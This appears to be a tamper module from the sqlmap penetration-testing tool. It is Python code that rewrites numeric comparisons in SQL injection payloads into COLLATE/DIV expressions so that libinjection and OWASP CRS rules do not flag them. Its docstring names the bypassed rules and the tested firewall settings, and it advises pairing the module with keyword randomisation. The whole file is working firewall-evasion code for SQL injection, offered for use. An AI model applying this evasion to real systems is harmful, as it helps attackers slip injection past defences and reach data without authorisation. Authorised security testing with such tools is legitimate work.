#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import re

from lib.core.enums import PRIORITY

__priority__ = PRIORITY.HIGHEST

COMPARISON_REGEX = r"(?i)\b(and|or)\b\s*\(*\s*(\d{1,10})\s*=\s*(\d{1,10})"
TRAILING_REGEX = r"(?i)\b(?:and|or)\b\s*\(*\s*\d{1,10}\s*=\s*\d{1,10}\s*$"

def dependencies():
    pass

def _replace(match):
    keyword, left, right = match.group(1), int(match.group(2)), int(match.group(3))
    low, high = (left, right) if left <= right else (right, left)
    return "%s(%d COLLATE utf8mb4_bin DIV %d)" % (keyword, low, high)

def tamper(payload, **kwargs):
    """
    Replaces a numeric boolean comparison (e.g. 'AND 4166=4984') with an
    equivalent COLLATE/DIV expression that libinjection and the classic CRS
    comparison signatures do not recognise as SQL injection

    Requirement:
        * MySQL
        * MariaDB

    Tested against:
        * MariaDB 11.4.2 with OWASP CRS 3.3.5 at paranoia level 2 and 3

    Notes:
        * '<a>=<b>' becomes '(<min> COLLATE utf8mb4_bin DIV <max>)': integer
          division returns 1 when the operands are equal and 0 when they are
          not, and the smaller operand is put first so a larger left operand
          cannot turn the result into 1 by accident
        * No '=' sign, no quote and no space directly after AND/OR remain,
          which is what the tautology and 'basic SQL authentication bypass'
          rules look for
        * A payload that ends in a bare comparison gets 'AND '1' appended,
          so the quote of the original query string closes that literal
          instead of opening a new one
        * Pair it with 'randomcase' to hide the remaining keywords

    >>> tamper("1 AND 1=2")
    "1 AND(1 COLLATE utf8mb4_bin DIV 2)AND '1"
    >>> tamper("1 AND 9004=3166")
    "1 AND(3166 COLLATE utf8mb4_bin DIV 9004)AND '1"
    >>> tamper("1 AND 2>1")
    '1 AND 2>1'
    """

    retVal = payload

    if payload:
        retVal = re.sub(COMPARISON_REGEX, _replace, payload)
        if re.search(TRAILING_REGEX, payload) and retVal.endswith(")"):
            retVal += "AND '1"

    return retVal
